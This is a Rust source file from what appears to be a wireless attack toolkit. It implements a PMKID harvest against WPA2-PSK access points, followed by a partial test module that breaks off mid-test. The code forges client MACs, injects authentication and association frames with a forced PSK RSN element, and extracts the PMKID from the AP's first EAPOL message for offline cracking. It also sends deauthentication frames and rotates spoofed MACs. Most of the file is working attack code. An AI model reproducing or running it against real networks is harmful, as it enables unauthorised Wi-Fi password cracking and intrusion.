//! PMKID harvest attack (hcxdumptool-style, native) (`campaigns/pmkid.py`).
//!
//! Sequence per attempt:
//!
//! 1. Inject Auth Req (Open System, seq=1) from a forged client MAC.
//! 2. Listen briefly for Auth Resp (status=0 means the AP will engage).
//! 3. Inject Assoc Req carrying a forced-PSK RSN IE (the AP's ciphers,
//!    AKM=PSK) + SSID + rates; a client selects one AKM, and PSK is what
//!    yields a harvestable PMKID; we bail first if the AP offers no PSK AKM.
//! 4. Wait for the AP's EAPOL M1. Many WPA2-PSK APs ship a PMKID KDE in the
//!    Key Data; the capture path populates `AP.handshakes[source].pmkid`.
//! 5. Deauth the AP and stop the moment M1 arrives. M1 is terminal: we can't
//!    send M2 (no PSK for its MIC), so a PMKID-less M1 means this AP exposes
//!    none. Give up rather than retry the same empty M1, and even on success
//!    the deauth frees the AP from retransmitting M1 for ~5s. We only rotate
//!    the MAC and retry when the AP stays *silent* (a lost Auth/Assoc).
//!
//! The attack returns the harvested 16-byte PMKID, or `None` if the AP
//! answers with a PMKID-less M1 (or never answers). Cracker-side, the save
//! path writes a `WPA*01*…` hashline whenever `hs.pmkid` is set.
//!
//! Typed differences (plan §41.9): the auth/assoc exchange is the injectable
//! [`AssociationBuilder`] boundary (the real exchange lands with Phase 6; the
//! baseline's tests drive the same surface through a mocked driver); the
//! M1 wait polls the registry (`RadioArray::access_point`) instead of aliasing
//! a live AP object; `hs.pmkid_akm = AKM_PSK` becomes the narrow
//! [`RadioArray::set_handshake_pmkid_akm`] registry label; the baseline's
//! kwargs (`attempts`, `m1_timeout`) become `with_attempts`/`with_m1_timeout`.

use std::collections::BTreeSet;
use std::io;
use std::thread;
use std::time::{Duration, Instant};

use wifit3_protocol::deauth::{REASON_DEAUTH_LEAVING, build_deauth};
use wifit3_protocol::ie::{force_psk_akm, rsn_ie};
use wifit3_protocol::mac::{mac_to_str, str_to_mac};
use wifit3_types::dot11::{AKM_PSK, CIPHER_CCMP, PmfPosture};
use wifit3_types::models::{AccessPoint, EapolHandshake};
use wifit3_types::newtypes::{Channel, MacAddress};
use wifit3_wireless::radio::{LeaseSpec, RadioArray, RadioInterface};
use wifit3_wireless::station::AssociationBuilder;

use crate::campaign::{Campaign, CampaignContext};
use crate::treelog;

/// Only plain PSK: the active harvester forces AKM=PSK and stops at M1, so it
/// yields the HMAC-SHA1 PMKID alone. (FT-PSK/PSK-SHA256 PMKIDs also crack but
/// need an M2; see the handshake-crack side.)
const HARVESTABLE_AKMS: [u8; 1] = [AKM_PSK];
/// Leaving-deauth burst: the path runs without active-monitor, so our TX is
/// un-ACKed — send it a few times.
const LEAVING_DEAUTH_COUNT: usize = 3;
const LEAVING_DEAUTH_GAP: Duration = Duration::from_millis(3);
/// M1 poll interval (the baseline's 0.05s sleep).
const M1_POLL: Duration = Duration::from_millis(50);
/// Settle after the leaving-deauth before reading the final handshake.
const POST_M1_SETTLE: Duration = Duration::from_millis(500);
/// Association rounds before giving up (the baseline's `attempts=3`).
const DEFAULT_ATTEMPTS: usize = 3;
/// M1 wait per attempt (the baseline's `m1_timeout=2.0`).
const DEFAULT_M1_TIMEOUT: Duration = Duration::from_secs(2);

/// Why a PMKID harvest failed.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum PmkidFail {
    /// AP only associates protected (802.11w) clients.
    PmfRequired,
    /// AP advertises contradictory MFPC/MFPR bits.
    PmfInvalid,
    /// AP offers no PSK AKM to harvest (e.g. SAE-only).
    NoPskAkm,
    /// M1 arrived but carried no PMKID KDE.
    NoKde,
    /// Never got an M1 (AP stayed silent).
    NoResponse,
}

impl PmkidFail {
    pub fn as_str(self) -> &'static str {
        match self {
            PmkidFail::PmfRequired => "pmf_required",
            PmkidFail::PmfInvalid => "pmf_invalid",
            PmkidFail::NoPskAkm => "no_psk_akm",
            PmkidFail::NoKde => "no_kde",
            PmkidFail::NoResponse => "no_response",
        }
    }
}

fn hex(bytes: &[u8]) -> String {
    bytes.iter().map(|byte| format!("{byte:02x}")).collect()
}

/// Run a PMKID harvest against a single AP.
pub struct PmkidHarvestAttack {
    array: Box<dyn RadioArray + Send>,
    ap: AccessPoint,
    association_builder: AssociationBuilder,
    attempts: usize,
    m1_timeout: Duration,
    bssid_bytes: [u8; 6],
    source_mac: Option<[u8; 6]>,
    fail_reason: Option<PmkidFail>,
    pmkid: Option<Vec<u8>>,
    /// The Assoc RSN IE (single AKM=PSK), rebuilt from the AP's ciphers.
    assoc_rsn_ie: Vec<u8>,
}

impl PmkidHarvestAttack {
    pub fn new(
        array: Box<dyn RadioArray + Send>,
        ap: AccessPoint,
        association_builder: AssociationBuilder,
    ) -> Self {
        let bssid_bytes = str_to_mac(&ap.bssid.to_string()).expect("ap bssid");
        Self {
            array,
            ap,
            association_builder,
            attempts: DEFAULT_ATTEMPTS,
            m1_timeout: DEFAULT_M1_TIMEOUT,
            bssid_bytes,
            source_mac: None,
            fail_reason: None,
            pmkid: None,
            assoc_rsn_ie: rsn_ie(CIPHER_CCMP),
        }
    }

    /// Association rounds before giving up (the baseline's `attempts` kwarg).
    pub fn with_attempts(mut self, attempts: usize) -> Self {
        self.attempts = attempts.max(1);
        self
    }

    /// M1 wait per attempt (the baseline's `m1_timeout` kwarg).
    pub fn with_m1_timeout(mut self, timeout: Duration) -> Self {
        self.m1_timeout = timeout;
        self
    }

    /// The harvested 16-byte PMKID, once.
    pub fn pmkid(&self) -> Option<&[u8]> {
        self.pmkid.as_deref()
    }

    pub fn fail_reason(&self) -> Option<PmkidFail> {
        self.fail_reason
    }

    /// The forged STA MAC we currently impersonate.
    pub fn client_mac(&self) -> String {
        self.source_mac.map(|mac| mac_to_str(&mac)).unwrap_or_default()
    }

    pub fn source_mac(&self) -> Option<[u8; 6]> {
        self.source_mac
    }

    /// The Assoc RSN IE actually sent (single PSK AKM, forced from the AP's).
    pub fn assoc_rsn_ie(&self) -> &[u8] {
        &self.assoc_rsn_ie
    }

    /// 802.11 Deauthentication (reason 3 = STA leaving) from our forged MAC
    /// to the AP.
    fn build_deauth_frame(&self) -> Vec<u8> {
        build_deauth(
            &self.bssid_bytes,
            &self.source_mac.expect("source mac"),
            &self.bssid_bytes,
            REASON_DEAUTH_LEAVING,
            false,
            [0, 0],
        )
    }

    /// Deauth the AP (×count) the instant we have M1 (we're done).
    fn send_leaving_deauths(&self, iface: &mut dyn RadioInterface) -> io::Result<()> {
        let frame = self.build_deauth_frame();
        for _ in 0..LEAVING_DEAUTH_COUNT {
            iface.send_no_wait(&frame)?;
            thread::sleep(LEAVING_DEAUTH_GAP);
        }
        Ok(())
    }

    /// The parser-recorded Handshake for our forged MAC on this AP once M1
    /// lands.
    fn received_m1(&self) -> Option<EapolHandshake> {
        let source = self.source_mac?;
        let client = MacAddress::parse(&mac_to_str(&source)).ok()?;
        self.array
            .access_point(&self.ap.bssid.to_string())
            .and_then(|ap| ap.handshakes.get(&client).cloned())
    }
}

impl Campaign for PmkidHarvestAttack {
    fn key(&self) -> &'static str {
        "pmkid"
    }

    fn button_id(&self) -> Option<&'static str> {
        Some("btn-pmkid")
    }

    fn idle_label(&self) -> &'static str {
        "PMKID"
    }

    fn run_label(&self) -> &'static str {
        "Stop PMKID"
    }

    fn idle_variant(&self) -> &'static str {
        "primary"
    }

    fn run_variant(&self) -> &'static str {
        "error"
    }

    /// Shown when the AP's RSN element advertises a harvestable (PSK) AKM, OR
    /// when its encryption isn't confirmed yet. Hidden for WPA1: the PMKID is
    /// an RSN KDE.
    fn visible(ap: &AccessPoint) -> bool
    where
        Self: Sized,
    {
        let akms: BTreeSet<u8> = ap.akm_suites.iter().copied().collect();
        if HARVESTABLE_AKMS.iter().any(|akm| akms.contains(akm)) && ap.rsn_valid {
            return true; // confirmed harvestable PSK
        }
        if !akms.is_empty() {
            return false; // confirmed AKM(s), none harvestable
        }
        // Unconfirmed → shown (the button stays gated by ineligible_reason).
        ap.encryption.is_empty() || ap.encryption == "Unknown"
    }

    /// None (enabled) once a PSK AKM is confirmed and the SSID is known.
    fn ineligible_reason(ap: &AccessPoint) -> Option<String>
    where
        Self: Sized,
    {
        if ap.is_hidden() {
            return Some("hidden SSID: can't associate".to_string());
        }
        if ap.akm_suites.iter().any(|akm| HARVESTABLE_AKMS.contains(akm)) {
            return None;
        }
        Some("encryption not confirmed yet (no beacon RSN)".to_string())
    }

    fn channel(&self) -> Option<Channel> {
        Some(self.ap.channel)
    }

    fn loop_body(&mut self, cx: &mut CampaignContext) -> Result<(), String> {
        self.fail_reason = None;

        let posture = self.ap.pmf_posture();
        if posture == PmfPosture::Required {
            self.fail_reason = Some(PmkidFail::PmfRequired);
        } else if posture == PmfPosture::Invalid {
            self.fail_reason = Some(PmkidFail::PmfInvalid);
        }
        if let Some(fail) = self.fail_reason {
            tracing::info!("[PMKID] {} has {} PMF, skipping.", self.ap.bssid, fail.as_str());
            return Ok(());
        }

        // Force a single AKM = PSK in our Assoc IE.
        let akm = HARVESTABLE_AKMS.iter().find(|akm| self.ap.akm_suites.contains(akm)).copied();
        let Some(akm) = akm else {
            self.fail_reason = Some(PmkidFail::NoPskAkm);
            tracing::info!(
                "[PMKID] {} offers no PSK AKM (akm_suites={:?}), can't harvest.",
                self.ap.bssid,
                self.ap.akm_suites
            );
            return Ok(());
        };
        let base_rsn = self.ap.rsn_ie.clone().unwrap_or_else(|| rsn_ie(CIPHER_CCMP));
        self.assoc_rsn_ie = force_psk_akm(&base_rsn, akm, self.ap.pmf_capable)
            .unwrap_or_else(|| rsn_ie(CIPHER_CCMP));
        tracing::info!(
            "[PMKID] forged Assoc RSN IE (AKM→PSK 0x{akm:02x}, mfp_capable={}): {}",
            self.ap.pmf_capable,
            hex(&self.assoc_rsn_ie)
        );

        let mut lease = self
            .array
            .lease(LeaseSpec {
                channel: self.ap.channel,
                bssid: Some(self.ap.bssid),
                enable_rx_acks: false,
                active_monitor: true,
            })
            .map_err(|error| error.to_string())?;
        self.source_mac = Some(lease.active_monitor_mac().expect("active monitor mac"));

        for attempt in 1..=self.attempts {
            if cx.stopped() {
                return Ok(());
            }
            if attempt > 1 {
                // A silent AP means a lost Auth/Assoc: rotate the MAC. A card
                // without spoofing keeps its MAC (the baseline returns the
                // unchanged monitor MAC).
                self.source_mac = lease.set_random_mac().ok().or(self.source_mac);
            }
            tracing::info!(
                "[PMKID] Attempt {attempt}/{}: Auth + Assoc Req to {} as {}",
                self.attempts,
                self.ap.bssid,
                self.client_mac()
            );
            cx.log(treelog::branch(&format!(
                "Auth → Assoc [dim bold](client: {})[/dim bold]{}",
                self.client_mac(),
                if attempt > 1 { format!(" [dim](retry {attempt})[/dim]") } else { String::new() }
            )));

            let source = self.source_mac.expect("source mac");
            let mut association = (self.association_builder)(lease.interface(), source);
            association.start();
            // The exchange's verdicts don't gate the harvest: M1 arrives
            // through the capture path regardless (a refused Assoc just means
            // no M1 → the MAC-rotation retry handles it).
            let _ = association.authenticate();
            let ssid =
                self.ap.ssid_bytes.as_ref().map(|bytes| bytes.as_bytes()).unwrap_or_default();
            let _ = association.associate_as(ssid);
            association.stop();

            // Poll the registry for our forged MAC's M1.
            let deadline = Instant::now() + self.m1_timeout;
            while Instant::now() < deadline {
                if cx.stopped() {
                    return Ok(());
                }
                if let Some(handshake) = self.received_m1() {
                    self.send_leaving_deauths(lease.interface())
                        .map_err(|error| error.to_string())?;
                    thread::sleep(POST_M1_SETTLE);
                    if let Some(pmkid) = handshake.pmkid {
                        if handshake.pmkid_akm.is_none() {
                            // we negotiated PSK in our Assoc
                            self.array.set_handshake_pmkid_akm(
                                &self.ap.bssid.to_string(),
                                &mac_to_str(&source),
                                AKM_PSK,
                            );
                        }
                        tracing::info!(
                            "[PMKID] Harvested {} from {} (STA {})",
                            hex(&pmkid),
                            self.ap.bssid,
                            mac_to_str(&source)
                        );
                        cx.log(treelog::branch(
                            "[bold]M1[/bold] received: [bright_green]PMKID present[/bright_green]",
                        ));
                        self.pmkid = Some(pmkid);
                        return Ok(());
                    }
                    self.fail_reason = Some(PmkidFail::NoKde);
                    tracing::info!(
                        "[PMKID] {} answered with a PMKID-less M1: this AP doesn't expose one; not retrying.",
                        self.ap.bssid
                    );
                    return Ok(());
                }
                thread::sleep(M1_POLL);
            }

            tracing::info!(
                "[PMKID] Attempt {attempt}: no M1 (AP silent), rotating MAC and retrying."
            );
            if attempt < self.attempts {
                cx.log(treelog::branch(&format!(
                    "{} [dim](AP silent, retrying…)[/dim]",
                    treelog::on_orange("M1 not received")
                )));
            }
        }

        self.fail_reason = Some(PmkidFail::NoResponse);
        Ok(())
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::sync::atomic::{AtomicUsize, Ordering};
    use std::sync::{Arc, Mutex};

    use wifit3_protocol::auth_assoc::{assoc_req, auth_req};
    use wifit3_protocol::mac::random_client_mac;
    use wifit3_types::newtypes::{Bssid, SsidBytes};
    use wifit3_wireless::radio::{RadioLease, RxCallback};
    use wifit3_wireless::station::{AssocState, Association};

    const BSSID: &str = "aa:bb:cc:dd:ee:01";
    const BSSID_BYTES: [u8; 6] = [0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x01];
    const AM_MAC: [u8; 6] = [0x02, 0xaa, 0xbb, 0xcc, 0xdd, 0xee];

    // ----- fakes ---------------------------------------------------------------

    /// A recording interface: every frame the campaign injects lands here.
    #[derive(Clone, Default)]
    struct SimIface {
        sent: Arc<Mutex<Vec<Vec<u8>>>>,
        subs: Arc<Mutex<Vec<RxCallback>>>,
    }

    impl SimIface {
        fn sent(&self) -> Vec<Vec<u8>> {
            self.sent.lock().unwrap().clone()
        }
        fn deauths(&self) -> Vec<Vec<u8>> {
            self.sent().into_iter().filter(|frame| frame.first() == Some(&0xc0)).collect()
        }
        fn assoc_reqs(&self) -> Vec<Vec<u8>> {
            self.sent().into_iter().filter(|frame| frame.first() == Some(&0x00)).collect()
        }
    }

    impl RadioInterface for SimIface {
        fn current_channel(&self) -> Channel {
            Channel::new(36)
        }
        fn set_channel(&mut self, _channel: Channel) -> io::Result<()> {
            Ok(())
        }
        fn send_no_wait(&mut self, frame: &[u8]) -> io::Result<()> {
            self.sent.lock().unwrap().push(frame.to_vec());
            Ok(())
        }
        fn send_until_ack(&mut self, _frame: &[u8], _max_retries: usize) -> io::Result<bool> {
            Ok(true)
        }
        fn enable_rx_acks(&mut self) -> io::Result<()> {
            Ok(())
        }
        fn disable_rx_acks(&mut self) -> io::Result<()> {
            Ok(())
        }
        fn register_rx_callback(&mut self, callback: RxCallback) -> u64 {
            let mut subs = self.subs.lock().unwrap();
            subs.push(callback);
            subs.len() as u64
        }
        fn unregister_rx_callback(&mut self, id: u64) {
            let mut subs = self.subs.lock().unwrap();
            if (id as usize) <= subs.len() {
                subs.remove(id as usize - 1);
            }
        }
    }

    /// The simulated AP context: the registry-side AP (M1 lands in its
    /// handshakes) + what the "AP" does on an Assoc Req.
    #[derive(Clone)]
    struct SimContext {
        ap: Arc<Mutex<AccessPoint>>,
        deliver_m1: bool,
        pmkid: Option<Vec<u8>>,
        iface: SimIface,
    }

    /// A lease over the sim interface. `spoofable` models the SPOOFABLE card:
    /// active monitor is armed (exited exactly once on release) and MAC
    /// rotation works; an unimplemented card keeps its MAC and arms nothing.
    struct FakeLease {
        iface: SimIface,
        spoofable: bool,
        am_mac: [u8; 6],
        exits: Arc<AtomicUsize>,
    }

    impl RadioLease for FakeLease {
        fn interface(&mut self) -> &mut dyn RadioInterface {
            &mut self.iface
        }
        fn active_monitor_mac(&self) -> Option<[u8; 6]> {
            Some(self.am_mac)
        }
        fn set_random_mac(&mut self) -> io::Result<[u8; 6]> {
            if self.spoofable {
                Ok(random_client_mac().expect("random mac"))
            } else {
                Ok(self.am_mac)
            }
        }
    }

    impl Drop for FakeLease {
        fn drop(&mut self) {
            if self.spoofable {
                self.exits.fetch_add(1, Ordering::SeqCst);
            }
        }
    }

    struct FakeArray {
        ap: Arc<Mutex<AccessPoint>>,
        spoofable: bool,
        deliver_m1: bool,
        pmkid: Option<Vec<u8>>,
        iface: SimIface,
        enters: Arc<AtomicUsize>,
        exits: Arc<AtomicUsize>,
        labeled: Arc<Mutex<Vec<(String, String, u8)>>>,
    }

    impl FakeArray {
        fn new(ap: AccessPoint, spoofable: bool, deliver_m1: bool, pmkid: Option<Vec<u8>>) -> Self {
            Self {
                ap: Arc::new(Mutex::new(ap)),
                spoofable,
                deliver_m1,
                pmkid,
                iface: SimIface::default(),
                enters: Arc::new(AtomicUsize::new(0)),
                exits: Arc::new(AtomicUsize::new(0)),
                labeled: Arc::new(Mutex::new(Vec::new())),
            }
        }
        fn context(&self) -> SimContext {
            SimContext {
                ap: Arc::clone(&self.ap),
                deliver_m1: self.deliver_m1,
                pmkid: self.pmkid.clone(),
                iface: self.iface.clone(),
            }
        }
    }

    impl RadioArray for FakeArray {
        fn wait_until(
            &self,
            condition: &mut dyn FnMut() -> bool,
            _timeout: Duration,
            _poll: Duration,
        ) -> bool {
            condition()
        }
        fn lease(&self, _spec: LeaseSpec) -> io::Result<Box<dyn RadioLease + Send>> {
            self.enters.fetch_add(1, Ordering::SeqCst);
            Ok(Box::new(FakeLease {
                iface: self.iface.clone(),
                spoofable: self.spoofable,
                am_mac: AM_MAC,
                exits: Arc::clone(&self.exits),
            }))
        }
        fn access_point(&self, bssid: &str) -> Option<AccessPoint> {
            let ap = self.ap.lock().unwrap();
            (ap.bssid.to_string().to_lowercase() == bssid.to_lowercase()).then(|| ap.clone())
        }
        fn clients(&self) -> Vec<(String, wifit3_types::models::Client)> {
            Vec::new()
        }
        fn forged_macs(&self) -> Vec<String> {
            Vec::new()
        }
        fn guessid(&self, _ap: &AccessPoint) -> String {
            String::new()
        }
        fn decloak(
            &self,
            _ap: &AccessPoint,
            _ssid: &str,
            _method: &str,
            _reveal_frame: Option<Vec<u8>>,
        ) {
        }
        fn set_handshake_pmkid_akm(&self, bssid: &str, client_mac: &str, akm: u8) {
            self.labeled.lock().unwrap().push((bssid.to_string(), client_mac.to_string(), akm));
        }
    }

    /// The fake Association: sends the real Auth/Assoc frames through the
    /// interface (the tests count them) and, when the "AP" delivers M1,
    /// records it in the registry AP's handshakes — the same observable path
    /// the capture sink drives in production.
    struct FakeAssociation {
        context: SimContext,
        our_mac: [u8; 6],
        ap: AccessPoint,
        state: AssocState,
    }

    impl Association for FakeAssociation {
        fn start(&mut self) {}
        fn stop(&mut self) {}
        fn authenticate(&mut self) -> bool {
            let bssid = str_to_mac(&self.ap.bssid.to_string()).expect("bssid");
            let frame = auth_req(&bssid, &self.our_mac);
            let _ = self.context.iface.send_no_wait(&frame);
            self.state = AssocState::Authenticated;
            true
        }
        fn auth_status(&self) -> Option<u16> {
            Some(0)
        }
        fn associate_as(&mut self, ssid_bytes: &[u8]) -> Option<u16> {
            let bssid = str_to_mac(&self.ap.bssid.to_string()).expect("bssid");
            let frame = assoc_req(
                &bssid,
                &self.our_mac,
                ssid_bytes,
                &rsn_ie(CIPHER_CCMP),
                i32::from(self.ap.channel.get()),
                None,
                self.ap.last_beacon_frame.as_deref(),
            );
            let _ = self.context.iface.send_no_wait(&frame);
            if self.context.deliver_m1 {
                // The AP "replies" with M1: record it in the AP's handshakes.
                let mut ap = self.context.ap.lock().unwrap();
                let client = MacAddress::parse(&mac_to_str(&self.our_mac)).expect("mac");
                let mut handshake = EapolHandshake::new(ap.bssid, client);
                handshake.pmkid = self.context.pmkid.clone();
                ap.handshakes.insert(client, handshake);
            }
            self.state = AssocState::Associated;
            Some(0)
        }
        fn associate(&mut self, attempts: usize) -> bool {
            // The harvest campaign drives authenticate/associate_as directly;
            // the full exchange is never exercised here.
            for _ in 0..attempts {
                if self.authenticate() && self.associate_as(b"").is_some() {
                    return true;
                }
            }
            false
        }
        fn fail_reason(&self) -> Option<String> {
            None
        }
        fn state(&self) -> AssocState {
            self.state
        }
        fn assoc_req_frame(&self, ssid_bytes: &[u8]) -> Vec<u8> {
            let bssid = str_to_mac(&self.ap.bssid.to_string()).expect("bssid");
            assoc_req(
                &bssid,
                &self.our_mac,
                ssid_bytes,
                &rsn_ie(CIPHER_CCMP),
                i32::from(self.ap.channel.get()),
                None,
                self.ap.last_beacon_frame.as_deref(),
            )
        }
    }

    // ----- fixtures --------------------------------------------------------------

    fn target(pmf_required: bool, pmf_capable: bool, akm_suites: &[u8]) -> AccessPoint {
        let mut ap = AccessPoint::new(Bssid::parse(BSSID).expect("bssid"));
        ap.channel = Channel::new(36);
        ap.ssid = Some("TESTNET".to_string());
        ap.ssid_bytes = Some(SsidBytes::new(b"TESTNET"));
        ap.pmf_required = pmf_required;
        ap.pmf_capable = pmf_capable;
        ap.akm_suites = akm_suites.to_vec();
        ap.rsn_valid = true;
        ap
    }

    struct Harness {
        attack: PmkidHarvestAttack,
        iface: SimIface,
        labeled: Arc<Mutex<Vec<(String, String, u8)>>>,
        enters: Arc<AtomicUsize>,
        exits: Arc<AtomicUsize>,
    }

    fn harvest(
        ap: AccessPoint,
        spoofable: bool,
        deliver_m1: bool,
        pmkid: Option<Vec<u8>>,
        attempts: usize,
        m1_timeout: Duration,
    ) -> Harness {
        let array = FakeArray::new(ap.clone(), spoofable, deliver_m1, pmkid.clone());
        let context = array.context();
        let iface = array.iface.clone();
        let labeled = Arc::clone(&array.labeled);
        let enters = Arc::clone(&array.enters);
        let exits = Arc::clone(&array.exits);
        let ap_for_builder = ap.clone();
        let attack = PmkidHarvestAttack::new(
            Box::new(array),
            ap,
            Box::new(move |_iface: &mut dyn RadioInterface, our_mac: [u8; 6]| {
                Box::new(FakeAssociation {
                    context: context.clone(),
                    our_mac,
                    ap: ap_for_builder.clone(),
                    state: AssocState::Unauthenticated,
                })
            }),
        )
        .with_attempts(attempts)
        .with_m1_timeout(m1_timeout);
        Harness { attack, iface, labeled, enters, exits }
    }

    fn run(attack: &mut PmkidHarvestAttack) {
        let mut cx = CampaignContext::new(
            Arc::new(std::sync::atomic::AtomicBool::new(false)),
            Box::new(|_message| {}),
        );
        attack.loop_body(&mut cx).expect("loop");
        attack.teardown().expect("teardown");
    }

    // ----- the mirrored harvest tests ---------------------------------------------

    #[test]
    fn success_returns_pmkid_and_bursts_deauth() {
        let pmkid = (0..16u8).collect::<Vec<u8>>();
        let Harness { mut attack, iface, labeled: _labeled, enters: _enters, exits: _exits } =
            harvest(
                target(false, false, &[0x02]),
                false,
                true,
                Some(pmkid.clone()),
                3,
                Duration::from_millis(50),
            );
        run(&mut attack);
        assert_eq!(attack.pmkid(), Some(pmkid.as_slice()));
        assert_eq!(attack.fail_reason(), None);
        assert_eq!(iface.deauths().len(), 3); // 3x leaving-deauth
        assert_eq!(iface.assoc_reqs().len(), 1); // no retry on success
    }

    #[test]
    fn empty_m1_deauths_does_not_retry_and_says_why() {
        let Harness { mut attack, iface, labeled: _labeled, enters: _enters, exits: _exits } =
            harvest(target(false, false, &[0x02]), false, true, None, 3, Duration::from_millis(50));
        run(&mut attack);
        assert_eq!(attack.pmkid(), None);
        assert_eq!(attack.fail_reason(), Some(PmkidFail::NoKde)); // specific, definitive reason
        assert_eq!(iface.deauths().len(), 3); // still deauth: we got M1
        assert_eq!(iface.assoc_reqs().len(), 1); // the fix: ONE attempt, not 3
    }

    #[test]
    fn silent_ap_retries_then_gives_up_without_deauth() {
        let Harness { mut attack, iface, labeled: _labeled, enters: _enters, exits: _exits } =
            harvest(
                target(false, false, &[0x02]),
                false,
                false,
                None,
                3,
                Duration::from_millis(20),
            );
        run(&mut attack);
        assert_eq!(attack.pmkid(), None);
        assert_eq!(attack.fail_reason(), Some(PmkidFail::NoResponse));
        assert_eq!(iface.assoc_reqs().len(), 3); // rotate + retry while silent
        assert!(iface.deauths().is_empty()); // never got M1 → nothing to leave
    }

    #[test]
    fn pmf_required_short_circuits_without_tx() {
        let Harness { mut attack, iface, labeled: _labeled, enters: _enters, exits: _exits } =
            harvest(target(true, true, &[0x02]), false, false, None, 3, Duration::from_millis(20));
        run(&mut attack);
        assert_eq!(attack.pmkid(), None);
        assert_eq!(attack.fail_reason(), Some(PmkidFail::PmfRequired));
        assert!(iface.sent().is_empty()); // don't even try: no auth/assoc/deauth
    }

    #[test]
    fn invalid_pmf_short_circuits_without_tx() {
        let Harness { mut attack, iface, labeled: _labeled, enters: _enters, exits: _exits } =
            harvest(target(true, false, &[0x02]), false, false, None, 3, Duration::from_millis(20));
        run(&mut attack);
        assert_eq!(attack.fail_reason(), Some(PmkidFail::PmfInvalid));
        assert!(iface.sent().is_empty());
    }

    #[test]
    fn no_psk_akm_short_circuits() {
        // SAE-only AP (WPA3) → no PSK PMK to harvest → bail before any TX.
        let Harness { mut attack, iface, labeled: _labeled, enters: _enters, exits: _exits } =
            harvest(
                target(false, false, &[0x08]),
                false,
                true,
                Some(vec![0; 16]),
                3,
                Duration::from_millis(20),
            );
        run(&mut attack);
        assert_eq!(attack.pmkid(), None);
        assert_eq!(attack.fail_reason(), Some(PmkidFail::NoPskAkm));
        assert!(iface.sent().is_empty());
    }

    #[test]
    fn active_monitor_armed_when_supported() {
        let pmkid = (0..16u8).collect::<Vec<u8>>();
        let Harness { mut attack, iface: _iface, labeled: _labeled, enters, exits } = harvest(
            target(false, false, &[0x02]),
            true,
            true,
            Some(pmkid),
            3,
            Duration::from_millis(50),
        );
        run(&mut attack);
        assert_eq!(attack.pmkid().expect("harvested").len(), 16);
        assert!(enters.load(Ordering::SeqCst) >= 1); // HW-ACK armed for our forged MAC
        assert_eq!(exits.load(Ordering::SeqCst), 1); // and torn down exactly once at the end
    }

    #[test]
    fn active_monitor_skipped_when_unsupported() {
        // Unimplemented spoofing → keep going un-ACKed, nothing armed to clear.
        let pmkid = (0..16u8).collect::<Vec<u8>>();
        let Harness { mut attack, iface: _iface, labeled: _labeled, enters: _enters, exits } =
            harvest(
                target(false, false, &[0x02]),
                false,
                true,
                Some(pmkid),
                3,
                Duration::from_millis(50),
            );
        run(&mut attack);
        assert_eq!(attack.pmkid().expect("harvested").len(), 16); // still harvests via the un-ACKed fallback
        assert_eq!(exits.load(Ordering::SeqCst), 0); // nothing armed → nothing to clear
    }

    #[test]
    fn build_deauth_frame_matches_the_baseline_shape() {
        let Harness {
            mut attack,
            iface: _iface,
            labeled: _labeled,
            enters: _enters,
            exits: _exits,
        } = harvest(
            target(false, false, &[0x02]),
            false,
            false,
            None,
            1,
            Duration::from_millis(20),
        );
        attack.source_mac = Some([0x02, 0xaa, 0xbb, 0xcc, 0xdd, 0xee]);
        let frame = attack.build_deauth_frame();
        assert_eq!(&frame[0..2], &[0xc0, 0x00]); // mgmt, subtype DEAUTH
        assert_eq!(&frame[4..10], &BSSID_BYTES); // addr1 = AP
        assert_eq!(&frame[10..16], &[0x02, 0xaa, 0xbb, 0xcc, 0xdd, 0xee]); // addr2 = us
        assert_eq!(&frame[16..22], &BSSID_BYTES); // addr3 = AP
        assert_eq!(&frame[24..26], &[0x03, 0x00]); // reason 3 = STA leaving
        assert_eq!(frame.len(), 26);
    }

    #[test]
    fn assoc_req_sends_the_beacons_ssid_element() {
        // The raw SSID element survives to the air (utf-8 and latin-1 SSIDs):
        // the campaign hands the registry's raw ssid_bytes to the exchange.
        for (element, payload) in [
            (b"\x00\x05Caf\xc3\xa9".to_vec(), b"Caf\xc3\xa9".to_vec()),
            (b"\x00\x04Caf\xe9".to_vec(), b"Caf\xe9".to_vec()),
        ] {
            let mut ap = target(false, false, &[0x02]);
            ap.ssid_bytes = Some(SsidBytes::from_vec(payload));
            let Harness { mut attack, iface, labeled: _labeled, enters: _enters, exits: _exits } =
                harvest(ap, false, true, Some(vec![0; 16]), 3, Duration::from_millis(50));
            run(&mut attack);
            let assocs = iface.assoc_reqs();
            assert_eq!(assocs.len(), 1);
            assert!(
                assocs[0].windows(element.len()).any(|window| window == element.as_slice()),
                "the raw ssid element {element:?} is in the assoc req"
            );
        }
    }

    // ----- additions (gates the baseline tests cover elsewhere) --------------------

    #[test]
    fn visible_and_ineligible_gates() {
        // Confirmed harvestable PSK → shown.
        assert!(<PmkidHarvestAttack as Campaign>::visible(&target(false, false, &[0x02])));
        // Confirmed AKM(s), none harvestable (SAE-only) → hidden.
        assert!(!<PmkidHarvestAttack as Campaign>::visible(&target(false, false, &[0x08])));
        // Unconfirmed encryption → shown (gated by ineligible_reason).
        let mut unconfirmed = target(false, false, &[]);
        unconfirmed.encryption = "Unknown".to_string();
        assert!(<PmkidHarvestAttack as Campaign>::visible(&unconfirmed));
        // WPA1-style: encryption confirmed but no RSN AKMs → hidden.
        let mut wpa = target(false, false, &[]);
        wpa.encryption = "WPA".to_string();
        assert!(!<PmkidHarvestAttack as Campaign>::visible(&wpa));

        // Hidden SSID → ineligible even with a PSK AKM.
        let mut hidden = target(false, false, &[0x02]);
        hidden.ssid = None;
        hidden.ssid_bytes = None;
        assert_eq!(
            <PmkidHarvestAttack as Campaign>::ineligible_reason(&hidden).as_deref(),
            Some("hidden SSID: can't associate")
        );
        // PSK confirmed → eligible.
        assert_eq!(
            <PmkidHarvestAttack as Campaign>::ineligible_reason(&target(false, false, &[0x02])),
            None
        );
        // No PSK AKM → the unconfirmed-encryption reason.
        assert_eq!(
            <PmkidHarvestAttack as Campaign>::ineligible_reason(&target(false, false, &[0x08]))
                .as_deref(),
            Some("encryption not confirmed yet (no beacon RSN)")
        );
    }

    #[test]
    fn harvested_pmkid_is_labeled_psk_in_the_registry() {
        let pmkid = (0..16u8).collect::<Vec<u8>>();
        let Harness { mut attack, iface: _iface, labeled, enters: _enters, exits: _exits } =
            harvest(
                target(false, false, &[0x02]),
                false,
                true,
                Some(pmkid),
                3,
                Duration::from_millis(50),
            );
        run(&mut attack);
        assert!(attack.pmkid().is_some());
        let labels = labeled.lock().unwrap();
